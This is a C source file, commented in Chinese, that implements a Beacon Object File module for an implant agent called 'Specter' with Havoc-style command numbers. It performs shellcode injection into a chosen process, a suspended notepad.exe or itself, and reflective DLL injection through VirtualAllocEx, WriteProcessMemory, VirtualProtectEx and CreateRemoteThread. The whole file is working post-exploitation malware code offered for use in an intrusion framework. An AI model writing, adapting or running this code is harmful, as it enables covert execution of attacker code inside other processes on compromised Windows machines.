/*
 * inject.c —— CommandInjectShellcode(24) / CommandInjectDll(22) / CommandSpawnDll(26)
 * 的 BOF 实现（仅 Windows / Specter 加载）。
 *
 * 入口：void go(char *args, int len)
 * 入参（小端）：
 *   [selector u32]
 *   selector==24 时：[way u32][method u32][x64 u32][shellcode: bytes][args: bytes]
 *                    且 way==1（Inject）时末尾再跟 [pid u32]
 *   selector==22 时：[technique u32][pid u32][loader: bytes][dll: bytes][params: bytes]
 *   selector==26 时：[loader: bytes][dll: bytes][args: bytes]
 * 出参：`[status u32]`，emit 种类 = selector。状态码与 DemonInjectError 同值：
 *   0 Success / 1 Failed / 2 InvalidParam / 3 ProcessArchMismatch。
 *
 * 算法与 agent/specter/src/dispatch/inject.rs 的 Windows 实现逐条对齐，
 * 唯一差别是错误只回状态码，不再经 tracing 打日志（BOF 里没有 tracing）。
 *
 * 刻意不用 CRT：BOF 加载器只解析 ntdll/kernel32 导出，内存清零一律手写循环。
 * 本文件从入参取指针，不拷贝大块数据，栈占用固定且很小。
 */

#include <windows.h>
#include <stdint.h>

__declspec(dllimport) int32_t SlEmitChunk(uint32_t kind, uint32_t seq, uint32_t total,
                                          const void *buf, uintptr_t len);

#define INJ_KIND_DLL 22u        /* CommandInjectDll 命令号，同时作为分片种类 */
#define INJ_KIND_SHELLCODE 24u  /* CommandInjectShellcode 命令号 */
#define INJ_KIND_SPAWN_DLL 26u  /* CommandSpawnDll 命令号 */

#define INJ_STATUS_SUCCESS 0u       /* DemonInjectError::Success */
#define INJ_STATUS_FAILED 1u        /* DemonInjectError::Failed */
#define INJ_STATUS_INVALID_PARAM 2u /* DemonInjectError::InvalidParam */

#define INJ_WAY_SPAWN 0u   /* DemonInjectWay::Spawn：新起挂起进程再注入 */
#define INJ_WAY_INJECT 1u  /* DemonInjectWay::Inject：按 PID 注入已有进程 */
#define INJ_WAY_EXECUTE 2u /* DemonInjectWay::Execute：注入当前进程 */

/* 与原生 inject_native 完全相同的进程访问权限组合。 */
#define INJ_ACCESS                                                              \
    ((DWORD)(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_CREATE_THREAD | \
             PROCESS_QUERY_INFORMATION))

/* 不依赖 CRT 的定长清零。 */
static void zero_bytes(void *dst, size_t n)
{
    unsigned char *p = (unsigned char *)dst;
    for (size_t i = 0; i < n; i++) {
        p[i] = 0;
    }
}

/* 小端 u32；越界返回 0，调用方据此放弃发片、让 Rust 回落原生。 */
static int read_u32_le(const unsigned char *buf, size_t len, size_t *off, uint32_t *out)
{
    size_t o = *off;
    if (o + 4 > len) {
        return 0;
    }
    *out = (uint32_t)buf[o] | ((uint32_t)buf[o + 1] << 8) | ((uint32_t)buf[o + 2] << 16) |
           ((uint32_t)buf[o + 3] << 24);
    *off = o + 4;
    return 1;
}

/* `[len u32][bytes]`，与 native parse_bytes_le 同格式。 */
static int read_bytes_le(const unsigned char *buf, size_t len, size_t *off,
                         const unsigned char **ptr, size_t *n)
{
    uint32_t raw_len = 0;
    if (!read_u32_le(buf, len, off, &raw_len)) {
        return 0;
    }
    size_t o = *off;
    if ((size_t)raw_len > len - o) {
        return 0;
    }
    *ptr = buf + o;
    *n = (size_t)raw_len;
    *off = o + (size_t)raw_len;
    return 1;
}

/* 注入三件都只回一个 u32，固定 1 片。 */
static void emit_status(uint32_t kind, uint32_t status)
{
    unsigned char raw[4];
    raw[0] = (unsigned char)status;
    raw[1] = (unsigned char)(status >> 8);
    raw[2] = (unsigned char)(status >> 16);
    raw[3] = (unsigned char)(status >> 24);
    SlEmitChunk(kind, 0, 1, raw, 4);
}

/* 分配 RW → 写入 → 改成 RX → 起远程线程。失败分支不释放，与原生保持一致。 */
static uint32_t write_and_execute(HANDLE process, const unsigned char *code, size_t code_len)
{
    LPVOID base = VirtualAllocEx(process, NULL, code_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (base == NULL) {
        return INJ_STATUS_FAILED;
    }

    SIZE_T written = 0;
    if (!WriteProcessMemory(process, base, code, code_len, &written)) {
        return INJ_STATUS_FAILED;
    }
    if (written != code_len) {
        return INJ_STATUS_FAILED;
    }

    DWORD old_protect = 0;
    if (!VirtualProtectEx(process, base, code_len, PAGE_EXECUTE_READ, &old_protect)) {
        return INJ_STATUS_FAILED;
    }

    HANDLE thread =
        CreateRemoteThread(process, NULL, 0, (LPTHREAD_START_ROUTINE)base, NULL, 0, NULL);
    if (thread == NULL || thread == INVALID_HANDLE_VALUE) {
        return INJ_STATUS_FAILED;
    }
    CloseHandle(thread);
    return INJ_STATUS_SUCCESS;
}

/* 按 PID 注入已有进程。 */
static uint32_t inject_into_process(uint32_t pid, const unsigned char *code, size_t code_len)
{
    HANDLE handle = OpenProcess(INJ_ACCESS, FALSE, (DWORD)pid);
    if (handle == NULL || handle == INVALID_HANDLE_VALUE) {
        return INJ_STATUS_FAILED;
    }
    uint32_t status = write_and_execute(handle, code, code_len);
    CloseHandle(handle);
    return status;
}

/* 注入当前进程（伪句柄，无需关闭）。 */
static uint32_t inject_into_self(const unsigned char *code, size_t code_len)
{
    return write_and_execute(GetCurrentProcess(), code, code_len);
}

/* 新起挂起进程再注入 shellcode。
 * 与原生 spawn_and_inject 行为一致：注入成功后也不 ResumeThread。 */
static uint32_t spawn_and_inject(const unsigned char *code, size_t code_len)
{
    WCHAR spawn_path[] = L"C:\\Windows\\System32\\notepad.exe";

    STARTUPINFOW si;
    zero_bytes(&si, sizeof(si));
    si.cb = (DWORD)sizeof(si);

    PROCESS_INFORMATION pi;
    zero_bytes(&pi, sizeof(pi));

    if (!CreateProcessW(spawn_path, NULL, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW | CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        return INJ_STATUS_FAILED;
    }

    uint32_t status = write_and_execute(pi.hProcess, code, code_len);
    if (status != INJ_STATUS_SUCCESS) {
        TerminateProcess(pi.hProcess, 1);
    }

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return status;
}

/* 把 loader 与 dll 连续写入同一个 RX 区，入口指向 loader 起始地址；
 * params 非空时单独分配一块并作为线程参数传入。 */
static uint32_t reflective_inject(HANDLE process, const unsigned char *loader, size_t loader_len,
                                  const unsigned char *dll, size_t dll_len,
                                  const unsigned char *params, size_t params_len)
{
    size_t total_size = loader_len + dll_len;
    LPVOID base = VirtualAllocEx(process, NULL, total_size, MEM_COMMIT | MEM_RESERVE,
                                 PAGE_READWRITE);
    if (base == NULL) {
        return INJ_STATUS_FAILED;
    }

    SIZE_T written = 0;
    if (!WriteProcessMemory(process, base, loader, loader_len, &written)) {
        return INJ_STATUS_FAILED;
    }

    LPVOID dll_base = (LPVOID)((uintptr_t)base + loader_len);
    if (!WriteProcessMemory(process, dll_base, dll, dll_len, &written)) {
        return INJ_STATUS_FAILED;
    }

    LPVOID param_addr = NULL;
    if (params_len > 0) {
        param_addr = VirtualAllocEx(process, NULL, params_len, MEM_COMMIT | MEM_RESERVE,
                                    PAGE_READWRITE);
        if (param_addr == NULL) {
            return INJ_STATUS_FAILED;
        }
        if (!WriteProcessMemory(process, param_addr, params, params_len, &written)) {
            return INJ_STATUS_FAILED;
        }
    }

    DWORD old_protect = 0;
    if (!VirtualProtectEx(process, base, total_size, PAGE_EXECUTE_READ, &old_protect)) {
        return INJ_STATUS_FAILED;
    }

    HANDLE thread = CreateRemoteThread(process, NULL, 0, (LPTHREAD_START_ROUTINE)base, param_addr,
                                       0, NULL);
    if (thread == NULL || thread == INVALID_HANDLE_VALUE) {
        return INJ_STATUS_FAILED;
    }
    CloseHandle(thread);
    return INJ_STATUS_SUCCESS;
}

/* selector==22：反射注入 DLL 到已有进程。 */
static uint32_t do_inject_dll(const unsigned char *body, size_t body_len)
{
    size_t off = 0;
    uint32_t technique = 0;
    uint32_t pid = 0;
    const unsigned char *loader = NULL;
    const unsigned char *dll = NULL;
    const unsigned char *params = NULL;
    size_t loader_len = 0;
    size_t dll_len = 0;
    size_t params_len = 0;

    if (!read_u32_le(body, body_len, &off, &technique)) {
        return INJ_STATUS_INVALID_PARAM;
    }
    (void)technique; /* native 同样不参与判定 */
    if (!read_u32_le(body, body_len, &off, &pid) ||
        !read_bytes_le(body, body_len, &off, &loader, &loader_len) ||
        !read_bytes_le(body, body_len, &off, &dll, &dll_len) ||
        !read_bytes_le(body, body_len, &off, &params, &params_len)) {
        return INJ_STATUS_INVALID_PARAM;
    }
    if (pid == 0) {
        return INJ_STATUS_INVALID_PARAM;
    }

    HANDLE handle = OpenProcess(INJ_ACCESS, FALSE, (DWORD)pid);
    if (handle == NULL || handle == INVALID_HANDLE_VALUE) {
        return INJ_STATUS_FAILED;
    }
    uint32_t status = reflective_inject(handle, loader, loader_len, dll, dll_len, params, params_len);
    CloseHandle(handle);
    return status;
}

/* selector==26：新起挂起进程后反射注入 DLL，成功再放行。 */
static uint32_t do_spawn_dll(const unsigned char *body, size_t body_len)
{
    size_t off = 0;
    const unsigned char *loader = NULL;
    const unsigned char *dll = NULL;
    const unsigned char *args = NULL;
    size_t loader_len = 0;
    size_t dll_len = 0;
    size_t args_len = 0;

    if (!read_bytes_le(body, body_len, &off, &loader, &loader_len) ||
        !read_bytes_le(body, body_len, &off, &dll, &dll_len) ||
        !read_bytes_le(body, body_len, &off, &args, &args_len)) {
        return INJ_STATUS_INVALID_PARAM;
    }

    WCHAR spawn_path[] = L"C:\\Windows\\System32\\notepad.exe";

    STARTUPINFOW si;
    zero_bytes(&si, sizeof(si));
    si.cb = (DWORD)sizeof(si);

    PROCESS_INFORMATION pi;
    zero_bytes(&pi, sizeof(pi));

    if (!CreateProcessW(spawn_path, NULL, NULL, NULL, FALSE,
                        CREATE_NO_WINDOW | CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
        return INJ_STATUS_FAILED;
    }

    uint32_t status = reflective_inject(pi.hProcess, loader, loader_len, dll, dll_len, args, args_len);
    if (status == INJ_STATUS_SUCCESS) {
        ResumeThread(pi.hThread);
    } else {
        TerminateProcess(pi.hProcess, 1);
    }

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return status;
}

void go(char *args, int len)
{
    if (args == NULL || len < 4) {
        return; /* 入参过短：不发片，Rust 侧看到零分片会回落原生 */
    }

    const unsigned char *p = (const unsigned char *)args;
    size_t total_len = (size_t)len;
    size_t off = 0;
    uint32_t selector = 0;
    if (!read_u32_le(p, total_len, &off, &selector)) {
        return;
    }

    const unsigned char *body = p + off;
    size_t body_len = total_len - off;
    uint32_t status = INJ_STATUS_INVALID_PARAM;

    if (selector == INJ_KIND_DLL) {
        status = do_inject_dll(body, body_len);
    } else if (selector == INJ_KIND_SPAWN_DLL) {
        status = do_spawn_dll(body, body_len);
    } else if (selector == INJ_KIND_SHELLCODE) {
        size_t o = 0;
        uint32_t way = 0;
        uint32_t method = 0;
        uint32_t x64 = 0;
        const unsigned char *code = NULL;
        const unsigned char *ignored_args = NULL;
        size_t code_len = 0;
        size_t ignored_len = 0;
        uint32_t target_pid = 0;

        /* method / x64 原生只解析不使用；这里照样读掉以对齐游标。 */
        if (!read_u32_le(body, body_len, &o, &way) ||
            !read_u32_le(body, body_len, &o, &method) ||
            !read_u32_le(body, body_len, &o, &x64) ||
            !read_bytes_le(body, body_len, &o, &code, &code_len) ||
            !read_bytes_le(body, body_len, &o, &ignored_args, &ignored_len)) {
            return; /* 解析失败：零分片回落原生，由原生给出 InvalidParam */
        }
        (void)method;
        (void)x64;
        (void)ignored_args;
        (void)ignored_len;

        if (way == INJ_WAY_INJECT) {
            if (!read_u32_le(body, body_len, &o, &target_pid)) {
                return;
            }
            if (target_pid == 0) {
                status = INJ_STATUS_INVALID_PARAM;
            } else {
                status = inject_into_process(target_pid, code, code_len);
            }
        } else if (way == INJ_WAY_SPAWN) {
            status = spawn_and_inject(code, code_len);
        } else if (way == INJ_WAY_EXECUTE) {
            status = inject_into_self(code, code_len);
        } else {
            status = INJ_STATUS_INVALID_PARAM;
        }
    } else {
        return; /* 未知 selector：不发片，回落原生 */
    }

    emit_status(selector, status);
}
